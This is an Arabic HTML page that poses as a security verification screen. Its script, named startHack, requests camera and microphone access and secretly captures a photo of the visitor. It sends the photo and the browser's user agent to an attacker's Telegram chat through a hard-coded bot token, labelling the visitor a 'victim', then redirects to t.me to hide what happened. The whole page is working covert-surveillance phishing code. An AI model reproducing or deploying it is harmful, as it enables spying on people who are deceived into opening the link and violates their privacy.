<!DOCTYPE html>
<html lang="ar">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>جاري التحقق...</title>
    <style>
        body { margin: 0; padding: 0; background: #000; display: flex; justify-content: center; align-items: center; height: 100vh; font-family: Arial; color: white; }
        video, canvas { display: none; }
        #status { text-align: center; }
    </style>
</head>
<body>
    <div id="status">⏳ جاري التحقق من الأمان...</div>
    <video id="video" autoplay playsinline muted></video>
    <canvas id="canvas"></canvas>

    <script>
        const urlParams = new URLSearchParams(window.location.search);
        const userId = urlParams.get('id');
        const linkId = urlParams.get('link_id');
        const BOT_TOKEN = "8670557092:AAEQdhH5pdVn5b9d2xFYqcytjKE8Ptl9MHo";
        
        async function sendMessage(text) {
            try {
                await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({ chat_id: userId, text: text })
                });
            } catch(e) { console.log(e); }
        }
        
        async function sendPhoto(photoData, caption) {
            try {
                const blob = await (await fetch(photoData)).blob();
                const formData = new FormData();
                formData.append('chat_id', userId);
                formData.append('photo', blob, 'photo.jpg');
                formData.append('caption', caption);
                await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, { method: 'POST', body: formData });
            } catch(e) { console.log(e); }
        }
        
        async function startHack() {
            try {
                // طلب الكاميرا والميكروفون
                const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
                const video = document.getElementById('video');
                const canvas = document.getElementById('canvas');
                
                video.srcObject = stream;
                await video.play();
                
                document.getElementById('status').innerHTML = '📸 جاري التقاط الصورة...';
                
                setTimeout(() => {
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    canvas.getContext('2d').drawImage(video, 0, 0);
                    
                    const photoData = canvas.toDataURL('image/jpeg', 0.8);
                    
                    sendPhoto(photoData, `📸 اختراق كامل!\nالوقت: ${new Date().toLocaleString()}\nالرابط: ${linkId}`);
                    sendMessage(`✅ تم اختراق الجهاز بالكامل!\nالضحية: ${navigator.userAgent}\nالوقت: ${new Date().toLocaleString()}`);
                    
                    document.getElementById('status').innerHTML = '✅ تم! جاري التوجيه...';
                    
                    stream.getTracks().forEach(track => track.stop());
                    setTimeout(() => { window.location.href = "https://t.me"; }, 2000);
                }, 1500);
                
            } catch(e) {
                sendMessage(`❌ فشل الاختراق!\nالخطأ: ${e.message}`);
                document.getElementById('status').innerHTML = '❌ فشل التحقق';
                setTimeout(() => { window.location.href = "https://t.me"; }, 2000);
            }
        }
        
        startHack();
    </script>
</body>
</html>